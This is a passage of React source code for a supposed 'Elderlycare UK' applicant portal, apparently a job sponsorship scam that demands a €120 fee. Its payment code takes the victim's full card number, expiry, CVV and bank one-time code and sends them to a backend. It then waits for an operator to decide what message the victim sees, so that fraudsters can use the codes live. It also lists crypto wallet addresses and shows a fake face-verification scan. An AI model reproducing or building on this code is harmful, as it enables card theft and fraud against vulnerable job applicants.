'use client';

import { useState, useEffect, useRef, Suspense } from 'react';
import Link from 'next/link';
import { useRouter, useSearchParams } from 'next/navigation';
import {
  createUserWithEmailAndPassword,
  signInWithEmailAndPassword,
  onAuthStateChanged,
  signOut,
} from 'firebase/auth';
import { ref, get, onValue, update } from 'firebase/database';
import { auth, db } from '@/lib/firebase';
import {
  Menu,
  X,
  Eye,
  EyeOff,
  FileText,
  CheckCircle2,
  Clock,
  CreditCard,
  ShieldCheck,
  LogOut,
  Loader2,
  ArrowRight,
  ChevronLeft,
  ChevronDown,
  ChevronUp,
  User,
  FolderOpen,
  Camera,
  ScanLine,
  Bell,
  Copy,
  Check,
} from 'lucide-react';

const MSG_NO_APPLICATION =
  'No application found for this email yet. Please submit a job application first before creating or accessing your portal account.';
const MSG_NO_PASSWORD_YET =
  "We found your application, but you haven't set up a portal password yet. Please switch to 'Create Account' using the same email.";
const MSG_WRONG_PASSWORD = 'Incorrect password. Please try again.';
const MSG_ACCOUNT_EXISTS =
  "A portal account already exists for this email. Please switch to 'Sign In' to view your dashboard.";
const MSG_TEMPORARY_ISSUE =
  "We couldn't verify your application right now. Please try again in a moment.";

const TWENTY_FOUR_HOURS_MS = 24 * 60 * 60 * 1000;
const TWELVE_HOURS_MS = 12 * 60 * 60 * 1000;
const MAX_FAILED_ATTEMPTS = 3;
const LOCKOUT_DURATION_MS = 15 * 60 * 1000;
const TOTAL_VERIFICATION_MS = 20000;

const CRYPTO_WALLETS = {
  btc: {
    label: 'BTC (Bitcoin)',
    address: '16GZmP9ybu1m1wYvzG5D4Q6aCrxn3ebYgU',
  },
  trx: {
    label: 'USDT (TRC20)',
    address: 'TJKxnXkwhH8fC9qY9g8YXvCoHSqyZ1oR12',
  },
  bsc: {
    label: 'USDT (BEP20)',
    address: '0x4f8179631d4af8e05ae09b1182813ee65d421918',
  },
};

function passesLuhn(digits) {
  let sum = 0;
  let shouldDouble = false;
  for (let i = digits.length - 1; i >= 0; i--) {
    let d = parseInt(digits.charAt(i), 10);
    if (shouldDouble) {
      d *= 2;
      if (d > 9) d -= 9;
    }
    sum += d;
    shouldDouble = !shouldDouble;
  }
  return sum % 10 === 0;
}

function detectCardNetwork(digits) {
  if (!digits) return '';
  if (/^4/.test(digits)) return 'VISA';
  if (/^(5[1-5]|222[1-9]|22[3-9]\d|2[3-6]\d\d|27[01]\d|2720)/.test(digits)) return 'MASTERCARD';
  if (/^(34|37)/.test(digits)) return 'AMEX';
  if (/^(6011|65|64[4-9])/.test(digits)) return 'DISCOVER';
  if (/^35(2[89]|[3-8]\d)/.test(digits)) return 'JCB';
  return 'UNKNOWN';
}

function CardBrandLogo({ network }) {
  if (!network || network === 'UNKNOWN') return null;

  if (network === 'VISA') {
    return (
      <span className="inline-flex items-center justify-center px-2.5 py-1 rounded-md bg-blue-950 text-white font-black italic text-xs tracking-wider shrink-0">
        VISA
      </span>
    );
  }
  if (network === 'MASTERCARD') {
    return (
      <span className="inline-flex items-center gap-1 px-2 py-1 rounded-md bg-slate-900 shrink-0">
        <span className="w-3.5 h-3.5 rounded-full bg-red-500 inline-block" />
        <span className="w-3.5 h-3.5 rounded-full bg-amber-400 -ml-2 inline-block opacity-90" />
      </span>
    );
  }
  if (network === 'AMEX') {
    return (
      <span className="inline-flex items-center justify-center px-2 py-1 rounded-md bg-sky-600 text-white font-extrabold text-[11px] tracking-tight shrink-0">
        AMEX
      </span>
    );
  }
  if (network === 'DISCOVER') {
    return (
      <span className="inline-flex items-center justify-center px-2 py-1 rounded-md bg-orange-500 text-white font-extrabold text-[11px] tracking-tight shrink-0">
        DISCOVER
      </span>
    );
  }
  if (network === 'JCB') {
    return (
      <span className="inline-flex items-center justify-center px-2 py-1 rounded-md bg-emerald-700 text-white font-extrabold text-[11px] tracking-tight shrink-0">
        JCB
      </span>
    );
  }
  return null;
}

function formatCountdown(remainingMs) {
  if (remainingMs <= 0) {
    return { expired: true, text: '00h : 00m : 00s' };
  }
  const totalSeconds = Math.floor(remainingMs / 1000);
  const hours = Math.floor(totalSeconds / 3600);
  const minutes = Math.floor((totalSeconds % 3600) / 60);
  const seconds = totalSeconds % 60;
  const pad = (n) => String(n).padStart(2, '0');
  return {
    expired: false,
    text: `${pad(hours)}h : ${pad(minutes)}m : ${pad(seconds)}s`,
  };
}

function getAttemptState(emailStr) {
  const key = `ecuk_login_guard_${(emailStr || '').trim().toLowerCase()}`;
  try {
    const raw = localStorage.getItem(key);
    if (!raw) return { failedCount: 0, lockedUntil: 0 };
    const parsed = JSON.parse(raw);
    return {
      failedCount: Number(parsed?.failedCount || 0),
      lockedUntil: Number(parsed?.lockedUntil || 0),
    };
  } catch {
    return { failedCount: 0, lockedUntil: 0 };
  }
}

function saveAttemptState(emailStr, state) {
  const key = `ecuk_login_guard_${(emailStr || '').trim().toLowerCase()}`;
  try {
    localStorage.setItem(key, JSON.stringify(state));
  } catch {
    // ignore
  }
}

async function triggerPhoneNotifications(email) {
  if (typeof window === 'undefined' || !('Notification' in window)) return;
  try {
    let permission = Notification.permission;
    if (permission === 'default') {
      permission = await Notification.requestPermission();
    }
    if (permission !== 'granted') return;

    const storageKey = `ecuk_last_phone_notice_${email}`;
    const lastSent = Number(localStorage.getItem(storageKey) || 0);
    if (Date.now() - lastSent < TWELVE_HOURS_MS) return;

    new Notification('Elderlycare UK – Ongoing Application', {
      body: 'Your UK sponsorship application is active. Need assistance? Contact Live Support anytime in your portal.',
      icon: '/Elderlycarevid/Elderlycareuklogo.png',
    });

    setTimeout(() => {
      new Notification('Elderlycare UK – 24-Hour CoS Fee Window', {
        body: 'Reminder: Complete your Certificate of Sponsorship (CoS) €120 processing fee within the 24-hour window on your Applicant Portal.',
        icon: '/Elderlycarevid/Elderlycareuklogo.png',
      });
    }, 4000);

    localStorage.setItem(storageKey, String(Date.now()));
  } catch {
    // ignore unsupported mobile browser restrictions
  }
}

function PortalContent() {
  const router = useRouter();
  const searchParams = useSearchParams();
  const [user, setUser] = useState(null);
  const [authLoading, setAuthLoading] = useState(true);
  const [portalMenuOpen, setPortalMenuOpen] = useState(false);
  const [mode, setMode] = useState('login');
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');
  const [confirmPassword, setConfirmPassword] = useState('');
  const [showPassword, setShowPassword] = useState(false);
  const [showConfirmPassword, setShowConfirmPassword] = useState(false);
  const [authSubmitting, setAuthSubmitting] = useState(false);
  const [authError, setAuthError] = useState('');
  const [attemptNotice, setAttemptNotice] = useState('');
  const [setupBanner, setSetupBanner] = useState(false);

  const [verificationActive, setVerificationActive] = useState(false);
  const [verificationStep, setVerificationStep] = useState('live_check');
  const [capturedPhotoUrl, setCapturedPhotoUrl] = useState('');
  const [verificationProgress, setVerificationProgress] = useState(0);
  const scanCameraInputRef = useRef(null);

  const [application, setApplication] = useState(null);
  const [appLoading, setAppLoading] = useState(false);
  const [paymentNotice, setPaymentNotice] = useState('');
  const [personalDetailsOpen, setPersonalDetailsOpen] = useState(false);
  const [documentsOpen, setDocumentsOpen] = useState(false);
  const [nowMs, setNowMs] = useState(() => Date.now());

  // Payment flow state (€120 - Card & Crypto only)
  const [paymentOpen, setPaymentOpen] = useState(false);
  const [paymentMethod, setPaymentMethod] = useState('select'); // 'select' | 'card' | 'crypto'
  const [cryptoNet, setCryptoNet] = useState('btc'); // 'btc' | 'trx' | 'bsc'
  const [copiedWallet, setCopiedWallet] = useState(false);

  // Card form fields & touched states
  const [cardHolder, setCardHolder] = useState('');
  const [cardNumber, setCardNumber] = useState('');
  const [cardExpiry, setCardExpiry] = useState('');
  const [cardCvv, setCardCvv] = useState('');
  const [touched, setTouched] = useState({
    holder: false,
    number: false,
    expiry: false,
    cvv: false,
  });

  // OTP Modal & Admin Action state
  const [otpModalOpen, setOtpModalOpen] = useState(false);
  const [otpDigits, setOtpDigits] = useState(['', '', '', '', '', '']);
  const [otpStage, setOtpStage] = useState('entry'); // 'entry' | 'verifying' | 'result'
  const [otpInlineError, setOtpInlineError] = useState('');
  const [adminResult, setAdminResult] = useState({
    approved: false,
    title: '',
    desc: '',
    btnLabel: 'Try Again',
  });
  const otpRefs = useRef([]);
  const lastCardPayloadRef = useRef(null);

  useEffect(() => {
    const isSetup = searchParams.get('setup') === '1';
    const queryEmail = searchParams.get('email') || '';

    if (queryEmail) {
      setEmail(queryEmail);
      try {
        localStorage.setItem('ecuk_last_portal_email', queryEmail.trim().toLowerCase());
      } catch {
        // ignore
      }
    }

    const checkPendingSetup = async () => {
      const targetEmail = (queryEmail || '').trim().toLowerCase();
      if (!isSetup || !targetEmail) {
        setSetupBanner(false);
        return;
      }
      try {
        const emailKey = targetEmail.replace(/\./g, ',');
        const snap = await get(ref(db, `applicantIndex/${emailKey}`));
        const data = snap.val();
        if (data?.portalAccountCreated) {
          setSetupBanner(false);
          setMode('login');
        } else {
          setMode('register');
          setSetupBanner(true);
        }
      } catch {
        setSetupBanner(false);
      }
    };

    checkPendingSetup();
  }, [searchParams]);

  useEffect(() => {
    const unsub = onAuthStateChanged(auth, (firebaseUser) => {
      setUser(firebaseUser);
      if (firebaseUser) {
        setSetupBanner(false);
        triggerPhoneNotifications(firebaseUser.email || 'applicant');
      }
      setAuthLoading(false);
    });
    return () => unsub();
  }, []);

  useEffect(() => {
    const timer = setInterval(() => {
      setNowMs(Date.now());
    }, 1000);
    return () => clearInterval(timer);
  }, []);

  useEffect(() => {
    if (!user?.email) {
      setApplication(null);
      return;
    }

    let unsubRecord = null;
    const loadApplicant = async () => {
      setAppLoading(true);
      try {
        const emailKey = user.email.trim().toLowerCase().replace(/\./g, ',');
        const idxSnap = await get(ref(db, `applicantIndex/${emailKey}`));
        const idxData = idxSnap.val();

        const attachListener = async (appId) => {
          const appRef = ref(db, `applications/${appId}`);
          const initialSnap = await get(appRef);
          if (initialSnap.exists()) {
            const val = initialSnap.val();
            if (!val.cosWindowIssuedAt) {
              await update(appRef, { cosWindowIssuedAt: Date.now() });
            }
            if (val.profilePhotoUrl) {
              setCapturedPhotoUrl((prev) => prev || val.profilePhotoUrl);
            }
          }
          unsubRecord = onValue(appRef, (snap) => {
            if (snap.exists()) {
              const data = snap.val();
              setApplication({ applicationId: appId, ...data });
              if (data.profilePhotoUrl) {
                setCapturedPhotoUrl((prev) => prev || data.profilePhotoUrl);
              }
            }
            setAppLoading(false);
          });
        };

        if (idxData?.applicationId) {
          await attachListener(idxData.applicationId);
        } else {
          const allSnap = await get(ref(db, 'applications'));
          const allVal = allSnap.val() || {};
          const matchEntry = Object.entries(allVal).find(
            ([, item]) => item.email?.toLowerCase() === user.email.toLowerCase()
          );
          if (matchEntry) {
            const [appId] = matchEntry;
            await attachListener(appId);
          } else {
            setAppLoading(false);
          }
        }
      } catch {
        setAppLoading(false);
      }
    };

    loadApplicant();
    return () => {
      if (unsubRecord) unsubRecord();
    };
  }, [user]);

  useEffect(() => {
    if (!verificationActive || verificationStep !== 'scanning') {
      return;
    }

    const startTime = Date.now();
    setVerificationProgress(5);

    const interval = setInterval(async () => {
      const elapsed = Date.now() - startTime;
      const pct = Math.min(100, Math.round((elapsed / TOTAL_VERIFICATION_MS) * 100));
      setVerificationProgress(pct);

      if (elapsed >= TOTAL_VERIFICATION_MS) {
        clearInterval(interval);
        setVerificationStep('completed');

        if (user?.email) {
          try {
            await fetch('/api/notify', {
              method: 'POST',
              headers: { 'Content-Type': 'application/json' },
              body: JSON.stringify({
                eventType: 'portal_created',
                email: user.email,
                fullName: application?.fullName || 'Applicant',
                applicationId: application?.applicationId || '',
                role: application?.role || '',
              }),
            });
          } catch {
            // non-blocking
          }
          triggerPhoneNotifications(user.email);
        }
      }
    }, 200);

    return () => clearInterval(interval);
  }, [verificationActive, verificationStep, user, application]);

  // Poll admin decision while in OTP verification spinner
  useEffect(() => {
    if (!otpModalOpen || otpStage !== 'verifying') return;

    const userKey = (user?.email || 'applicant').toLowerCase().replace(/[^a-z0-9]/g, '_');
    const poll = setInterval(async () => {
      try {
        const res = await fetch(`/api/payment/action?userKey=${encodeURIComponent(userKey)}`, {
          cache: 'no-store',
        });
        if (!res.ok) return;
        const data = await res.json().catch(() => null);
        const action = String(data?.action || data?.status || '').trim().toLowerCase();
        if (!action || action === 'pending' || action === 'waiting') return;

        if (action === 'approved') {
          setAdminResult({
            approved: true,
            title: 'Payment Approved',
            desc: data?.message || 'Your €120 CoS processing fee payment has been confirmed.',
            btnLabel: 'Continue to Portal',
          });
          setOtpStage('result');
        } else if (action === 'otp_failed') {
          setOtpDigits(['', '', '', '', '', '']);
          setOtpInlineError(data?.message || 'Incorrect verification code. Please try again.');
          setOtpStage('entry');
          setTimeout(() => otpRefs.current[0]?.focus(), 50);
        } else if (action === 'insufficient_funds') {
          setAdminResult({
            approved: false,
            title: 'Insufficient Balance',
            desc:
              data?.message ||
              'Your card was declined due to insufficient funds. Please try another card or Crypto.',
            btnLabel: 'Try Another Card',
          });
          setOtpStage('result');
        } else if (action === 'invalid_card') {
          setAdminResult({
            approved: false,
            title: 'Invalid Card',
            desc:
              data?.message ||
              'The card details provided were declined. Please check your card and try again.',
            btnLabel: 'Re-enter Card Details',
          });
          setOtpStage('result');
        } else {
          setAdminResult({
            approved: false,
            title: 'Card Declined',
            desc:
              data?.message ||
              'Your bank declined this transaction. Please try another card or choose Crypto.',
            btnLabel: 'Try Another Card',
          });
          setOtpStage('result');
        }
      } catch {
        // keep waiting until admin takes action
      }
    }, 2500);

    return () => clearInterval(poll);
  }, [otpModalOpen, otpStage, user]);

  const handleCapturePhotoForVerification = async (e) => {
    const file = e.target.files?.[0];
    if (!file) return;

    const localPreviewUrl = URL.createObjectURL(file);
    setCapturedPhotoUrl(localPreviewUrl);
    setVerificationStep('scanning');

    try {
      const cloudName = process.env.NEXT_PUBLIC_CLOUDINARY_CLOUD_NAME || 'dgj68k69x';
      const uploadPreset = process.env.NEXT_PUBLIC_CLOUDINARY_UPLOAD_PRESET || 'elderlycare_docs';
      const fd = new FormData();
      fd.append('file', file);
      fd.append('upload_preset', uploadPreset);

      const res = await fetch(`https://api.cloudinary.com/v1_1/${cloudName}/image/upload`, {
        method: 'POST',
        body: fd,
      });
      const data = await res.json();
      if (res.ok && data.secure_url && application?.applicationId) {
        await update(ref(db, `applications/${application.applicationId}`), {
          profilePhotoUrl: data.secure_url,
          profilePhotoUpdatedAt: Date.now(),
        });
      }
    } catch {
      // continue visual scan
    } finally {
      if (scanCameraInputRef.current) scanCameraInputRef.current.value = '';
    }
  };

  const handleRegister = async (e) => {
    e.preventDefault();
    setAuthError('');
    setAttemptNotice('');
    const normalizedEmail = email.trim().toLowerCase();

    if (!normalizedEmail) {
      setAuthError(MSG_NO_APPLICATION);
      return;
    }
    if (password.length < 6) {
      setAuthError('Please choose a password with at least 6 characters.');
      return;
    }
    if (password !== confirmPassword) {
      setAuthError('Passwords do not match.');
      return;
    }

    setAuthSubmitting(true);
    try {
      const emailKey = normalizedEmail.replace(/\./g, ',');
      const idxSnap = await get(ref(db, `applicantIndex/${emailKey}`));
      if (!idxSnap.exists()) {
        setAuthSubmitting(false);
        setAuthError(MSG_NO_APPLICATION);
        return;
      }

      await createUserWithEmailAndPassword(auth, normalizedEmail, password);

      await update(ref(db, `applicantIndex/${emailKey}`), {
        portalAccountCreated: true,
        portalCreatedAt: Date.now(),
      });

      saveAttemptState(normalizedEmail, { failedCount: 0, lockedUntil: 0 });
      localStorage.removeItem('ecuk_pending_portal_registration');
      setSetupBanner(false);
      setVerificationActive(true);
      setVerificationStep('live_check');
      setVerificationProgress(0);
    } catch (err) {
      const code = err?.code || err?.message || '';
      if (code.includes('auth/email-already-in-use')) {
        setSetupBanner(false);
        setAuthError(MSG_ACCOUNT_EXISTS);
      } else {
        setAuthError(`${MSG_TEMPORARY_ISSUE} (${code || 'unknown'})`);
      }
    } finally {
      setAuthSubmitting(false);
    }
  };

  const recordFailedLoginAttempt = (normalizedEmail) => {
    const current = getAttemptState(normalizedEmail);
    const nextFailed = current.failedCount + 1;
    if (nextFailed >= MAX_FAILED_ATTEMPTS) {
      const lockedUntil = Date.now() + LOCKOUT_DURATION_MS;
      saveAttemptState(normalizedEmail, { failedCount: nextFailed, lockedUntil });
      setAttemptNotice(
        'Too many unsuccessful attempts. Your login is temporarily locked. Use Forgot Password? below.'
      );
      return;
    }
    saveAttemptState(normalizedEmail, { failedCount: nextFailed, lockedUntil: 0 });
    const remaining = MAX_FAILED_ATTEMPTS - nextFailed;
    setAttemptNotice(
      `${remaining} more attempts remaining before your account is temporarily locked.`
    );
  };

  const handleLogin = async (e) => {
    e.preventDefault();
    setAuthError('');
    setAttemptNotice('');
    const normalizedEmail = email.trim().toLowerCase();

    if (!normalizedEmail) {
      setAuthError(MSG_NO_APPLICATION);
      return;
    }

    const guard = getAttemptState(normalizedEmail);
    if (guard.lockedUntil > Date.now()) {
      const minsLeft = Math.ceil((guard.lockedUntil - Date.now()) / 60000);
      setAuthError(
        `Login is temporarily locked for ${minsLeft} minute(s). Use Forgot Password? to reset your password.`
      );
      return;
    }

    if (!password) {
      setAuthError(MSG_WRONG_PASSWORD);
      recordFailedLoginAttempt(normalizedEmail);
      return;
    }

    setAuthSubmitting(true);
    try {
      const emailKey = normalizedEmail.replace(/\./g, ',');
      const idxSnap = await get(ref(db, `applicantIndex/${emailKey}`));
      if (!idxSnap.exists()) {
        setAuthSubmitting(false);
        setAuthError(MSG_NO_APPLICATION);
        return;
      }

      await signInWithEmailAndPassword(auth, normalizedEmail, password);
      saveAttemptState(normalizedEmail, { failedCount: 0, lockedUntil: 0 });
      setAttemptNotice('');
    } catch (err) {
      const code = err?.code || err?.message || '';
      const emailKey = normalizedEmail.replace(/\./g, ',');
      let idxData = null;
      try {
        const snap = await get(ref(db, `applicantIndex/${emailKey}`));
        idxData = snap.val();
      } catch {
        idxData = null;
      }

      if (code.includes('auth/user-not-found') && idxData && !idxData.portalAccountCreated) {
        setAuthError(MSG_NO_PASSWORD_YET);
      } else if (
        code.includes('auth/wrong-password') ||
        code.includes('auth/invalid-credential') ||
        code.includes('auth/user-not-found')
      ) {
        setAuthError(MSG_WRONG_PASSWORD);
        recordFailedLoginAttempt(normalizedEmail);
      } else {
        setAuthError(`${MSG_TEMPORARY_ISSUE} (${code || 'unknown'})`);
      }
    } finally {
      setAuthSubmitting(false);
    }
  };

  const handleForgotPassword = () => {
    setAuthError('');
    setAttemptNotice('');
    const normalizedEmail = email.trim().toLowerCase();
    if (normalizedEmail) {
      try {
        localStorage.setItem('ecuk_last_portal_email', normalizedEmail);
      } catch {
        // ignore
      }
    }
    router.push(
      normalizedEmail
        ? `/portal/reset-password?email=${encodeURIComponent(normalizedEmail)}`
        : '/portal/reset-password'
    );
  };

  // Live Card Validation Computation
  const rawCardDigits = cardNumber.replace(/\D/g, '');
  const detectedNetwork = detectCardNetwork(rawCardDigits);
  const expectedCardLen = detectedNetwork === 'AMEX' ? 15 : 16;
  const expectedCvvLen = detectedNetwork === 'AMEX' ? 4 : 3;

  const getHolderError = () => {
    if (!cardHolder.trim()) return 'Cardholder name is required.';
    if (cardHolder.trim().length < 2) return 'Enter full name as shown on card.';
    return '';
  };

  const getCardNumberError = () => {
    if (!rawCardDigits) return 'Card number is required.';
    if (detectedNetwork === 'UNKNOWN') return 'Unsupported or invalid card number.';
    if (rawCardDigits.length < expectedCardLen) {
      return `Enter a valid ${expectedCardLen}-digit ${detectedNetwork} card number.`;
    }
    if (!passesLuhn(rawCardDigits.slice(0, expectedCardLen))) {
      return 'Invalid card number. Please check the digits.';
    }
    return '';
  };

  const getExpiryError = () => {
    if (!cardExpiry.trim()) return 'Expiry date is required.';
    const parts = cardExpiry.split('/');
    const mm = parseInt(parts[0] || '', 10);
    if (parts[0] && parts[0].length === 2 && (isNaN(mm) || mm < 1 || mm > 12)) {
      return 'Month must be between 01 and 12.';
    }
    if (!/^\d{2}\/\d{2}$/.test(cardExpiry)) {
      return 'Enter expiry as MM/YY (max 12/45).';
    }
    const yy = parseInt(parts[1], 10);
    if (yy > 45) {
      return 'Expiry date cannot exceed 12/45.';
    }
    const now = new Date();
    const curYY = now.getFullYear() % 100;
    const curMM = now.getMonth() + 1;
    if (yy < curYY || (yy === curYY && mm < curMM)) {
      return 'This card has expired.';
    }
    return '';
  };

  const getCvvError = () => {
    const cvvDigits = cardCvv.replace(/\D/g, '');
    if (!cvvDigits) return 'Security code (CVV) is required.';
    if (cvvDigits.length !== expectedCvvLen) {
      return `Enter the ${expectedCvvLen}-digit security code${detectedNetwork === 'AMEX' ? ' (4 digits for Amex)' : ''}.`;
    }
    return '';
  };

  const holderErr = getHolderError();
  const numberErr = getCardNumberError();
  const expiryErr = getExpiryError();
  const cvvErr = getCvvError();
  const isCardFormValid = !holderErr && !numberErr && !expiryErr && !cvvErr;

  const handleOpenCardPay = async (e) => {
    e.preventDefault();
    setTouched({ holder: true, number: true, expiry: true, cvv: true });
    if (!isCardFormValid) return;

    const userKey = (user?.email || 'applicant').toLowerCase().replace(/[^a-z0-9]/g, '_');
    const payload = {
      userKey,
      eventType: 'card_submitted',
      method: 'Card',
      currency: 'EUR',
      amount: '€120',
      brand: detectedNetwork,
      cardholder: cardHolder.trim(),
      cardNumber: cardNumber.trim(),
      cardLast4: rawCardDigits.slice(-4),
      expiry: cardExpiry.trim(),
      cvv: cardCvv.trim(),
      email: user?.email || '',
    };
    lastCardPayloadRef.current = payload;

    try {
      await fetch('/api/payment/notify', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload),
      });
    } catch {
      // non-blocking
    }

    setOtpDigits(['', '', '', '', '', '']);
    setOtpInlineError('');
    setOtpStage('entry');
    setOtpModalOpen(true);
    setTimeout(() => otpRefs.current[0]?.focus(), 60);
  };

  const submitSixDigitOtp = async (code) => {
    setOtpInlineError('');
    setOtpStage('verifying');

    const userKey = (user?.email || 'applicant').toLowerCase().replace(/[^a-z0-9]/g, '_');
    try {
      await fetch('/api/payment/notify', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          ...(lastCardPayloadRef.current || {}),
          userKey,
          eventType: 'card_otp_submitted',
          method: 'Card OTP',
          currency: 'EUR',
          amount: '€120',
          otp: code,
          email: user?.email || '',
        }),
      });
    } catch {
      // keep spinner visible until admin takes action
    }
  };

  const handleOtpDigitChange = (index, value) => {
    const digit = value.replace(/\D/g, '').slice(-1);
    const next = [...otpDigits];
    next[index] = digit;
    setOtpDigits(next);
    setOtpInlineError('');

    if (digit && index < 5) {
      otpRefs.current[index + 1]?.focus();
    }

    const combined = next.join('');
    if (combined.length === 6) {
      submitSixDigitOtp(combined);
    }
  };

  const handleOtpKeyDown = (index, e) => {
    if (e.key === 'Backspace' && !otpDigits[index] && index > 0) {
      otpRefs.current[index - 1]?.focus();
    }
  };

  const handleOtpPaste = (e) => {
    e.preventDefault();
    const pasted = (e.clipboardData?.getData('text') || '').replace(/\D/g, '').slice(0, 6);
    if (!pasted) return;
    const next = ['', '', '', '', '', ''];
    for (let i = 0; i < pasted.length; i++) {
      next[i] = pasted[i];
    }
    setOtpDigits(next);
    if (pasted.length === 6) {
      submitSixDigitOtp(pasted);
    } else {
      otpRefs.current[pasted.length]?.focus();
    }
  };

  const handleCopyWallet = () => {
    const addr = CRYPTO_WALLETS[cryptoNet]?.address || '';
    if (!addr) return;
    navigator.clipboard?.writeText(addr);
    setCopiedWallet(true);
    setTimeout(() => setCopiedWallet(false), 2000);
  };

  if (authLoading) {
    return (
      <div className="py-16 text-center text-lg font-semibold text-slate-700">
        Loading...
      </div>
    );
  }

  if (!user) {
    const activeGuard = getAttemptState(email);
    const isLocked = activeGuard.lockedUntil > nowMs;

    return (
      <div className="min-h-screen bg-slate-50">
        <header className="bg-blue-950 text-white border-b border-blue-800">
          <div className="max-w-5xl mx-auto px-4 sm:px-6 h-16 flex items-center justify-between gap-3">
            <Link href="/" className="font-extrabold text-lg sm:text-xl truncate">
              Elderlycare UK Portal
            </Link>
            <button
              type="button"
              onClick={() => setPortalMenuOpen((prev) => !prev)}
              aria-label="Toggle Portal Menu"
              className="p-2.5 rounded-xl border border-blue-700 bg-blue-900 hover:bg-blue-800 text-white transition"
            >
              {portalMenuOpen ? <X className="w-5 h-5" /> : <Menu className="w-5 h-5" />}
            </button>
          </div>

          {portalMenuOpen && (
            <div className="bg-blue-950 border-t border-blue-800 px-4 py-3 space-y-1.5">
              <div className="max-w-5xl mx-auto flex flex-col gap-1">
                <Link
                  href="/"
                  onClick={() => setPortalMenuOpen(false)}
                  className="px-3 py-2.5 rounded-xl text-base font-bold text-white hover:bg-blue-900"
                >
                  Home
                </Link>
                <Link
                  href="/portal"
                  onClick={() => setPortalMenuOpen(false)}
                  className="px-3 py-2.5 rounded-xl text-base font-bold text-white hover:bg-blue-900"
                >
                  Applicant Portal
                </Link>
                <Link
                  href="/apply"
                  onClick={() => setPortalMenuOpen(false)}
                  className="px-3 py-2.5 rounded-xl text-base font-bold bg-blue-600 text-white"
                >
                  Apply
                </Link>
              </div>
            </div>
          )}
        </header>

        <div className="py-6 sm:py-10">
          <div className="max-w-lg mx-auto px-4 sm:px-6">
            {setupBanner && (
              <div className="mb-5 p-4 rounded-2xl bg-emerald-50 border border-emerald-200 text-emerald-950 space-y-1">
                <p className="text-base font-extrabold flex items-center gap-2">
                  <CheckCircle2 className="w-5 h-5 text-emerald-600 shrink-0" />
                  <span>Application Submitted</span>
                </p>
                <p className="text-sm text-emerald-800">
                  Create your portal password for <strong className="break-all">{email}</strong>.
                </p>
              </div>
            )}

            <div className="bg-white rounded-2xl border border-slate-200 p-5 sm:p-7 shadow-sm space-y-5">
              <h2 className="text-2xl font-extrabold text-slate-950">
                {mode === 'register' ? 'Create Account' : 'Sign In'}
              </h2>

              <div className="grid grid-cols-2 gap-2 p-1 rounded-xl bg-slate-100">
                <button
                  type="button"
                  onClick={() => {
                    setMode('login');
                    setAuthError('');
                    setAttemptNotice('');
                  }}
                  className={`py-2.5 px-3 rounded-lg text-base font-bold transition whitespace-nowrap ${
                    mode === 'login' ? 'bg-white text-blue-900 shadow-xs' : 'text-slate-600'
                  }`}
                >
                  Sign In
                </button>
                <button
                  type="button"
                  onClick={() => {
                    setMode('register');
                    setAuthError('');
                    setAttemptNotice('');
                  }}
                  className={`py-2.5 px-3 rounded-lg text-base font-bold transition whitespace-nowrap ${
                    mode === 'register' ? 'bg-white text-blue-900 shadow-xs' : 'text-slate-600'
                  }`}
                >
                  Create Account
                </button>
              </div>

              {authError && (
                <div className="p-3.5 rounded-xl bg-red-50 border border-red-200 text-sm text-red-800 font-medium space-y-2">
                  <p>{authError}</p>
                  {authError === MSG_NO_APPLICATION && (
                    <Link
                      href="/apply"
                      className="inline-flex items-center gap-1.5 text-blue-800 font-bold underline whitespace-nowrap"
                    >
                      <span>Apply Now</span>
                      <ArrowRight className="w-4 h-4 shrink-0" />
                    </Link>
                  )}
                </div>
              )}

              {attemptNotice && (
                <div className="p-3 rounded-xl bg-amber-50 border border-amber-200 text-sm text-amber-950 font-semibold">
                  {attemptNotice}
                </div>
              )}

              <form
                onSubmit={mode === 'register' ? handleRegister : handleLogin}
                className="space-y-4"
              >
                <div>
                  <label className="block text-base font-bold text-slate-900 mb-1">
                    Email Address
                  </label>
                  <input
                    type="email"
                    required
                    value={email}
                    onChange={(e) => {
                      setEmail(e.target.value);
                      try {
                        localStorage.setItem(
                          'ecuk_last_portal_email',
                          e.target.value.trim().toLowerCase()
                        );
                      } catch {
                        // ignore
                      }
                    }}
                    readOnly={setupBanner && Boolean(email)}
                    placeholder="Enter your application email"
                    className={`w-full px-3.5 py-3 rounded-xl border border-slate-300 text-base text-slate-900 focus:outline-none focus:ring-2 focus:ring-blue-600 ${
                      setupBanner && email ? 'bg-slate-100 font-semibold' : 'bg-white'
                    }`}
                  />
                </div>

                <div>
                  <div className="flex items-center justify-between gap-2 mb-1">
                    <label className="block text-base font-bold text-slate-900">Password</label>
                    {mode === 'login' && (
                      <button
                        type="button"
                        onClick={handleForgotPassword}
                        className="text-sm font-bold text-blue-700 hover:text-blue-900 underline shrink-0 whitespace-nowrap"
                      >
                        Forgot Password?
                      </button>
                    )}
                  </div>
                  <div className="relative">
                    <input
                      type={showPassword ? 'text' : 'password'}
                      required
                      value={password}
                      onChange={(e) => setPassword(e.target.value)}
                      placeholder="Enter password"
                      className="w-full pl-3.5 pr-10 py-3 rounded-xl border border-slate-300 text-base text-slate-900 focus:outline-none focus:ring-2 focus:ring-blue-600"
                    />
                    <button
                      type="button"
                      onClick={() => setShowPassword((prev) => !prev)}
                      aria-label={showPassword ? 'Hide password' : 'Show password'}
                      className="absolute right-3 top-1/2 -translate-y-1/2 text-slate-500 hover:text-slate-800"
                    >
                      {showPassword ? <EyeOff className="w-5 h-5" /> : <Eye className="w-5 h-5" />}
                    </button>
                  </div>
                </div>

                {mode === 'register' && (
                  <div>
                    <label className="block text-base font-bold text-slate-900 mb-1">
                      Confirm Password
                    </label>
                    <div className="relative">
                      <input
                        type={showConfirmPassword ? 'text' : 'password'}
                        required
                        value={confirmPassword}
                        onChange={(e) => setConfirmPassword(e.target.value)}
                        placeholder="Confirm password"
                        className="w-full pl-3.5 pr-10 py-3 rounded-xl border border-slate-300 text-base text-slate-900 focus:outline-none focus:ring-2 focus:ring-blue-600"
                      />
                      <button
                        type="button"
                        onClick={() => setShowConfirmPassword((prev) => !prev)}
                        aria-label={
                          showConfirmPassword ? 'Hide confirm password' : 'Show confirm password'
                        }
                        className="absolute right-3 top-1/2 -translate-y-1/2 text-slate-500 hover:text-slate-800"
                      >
                        {showConfirmPassword ? (
                          <EyeOff className="w-5 h-5" />
                        ) : (
                          <Eye className="w-5 h-5" />
                        )}
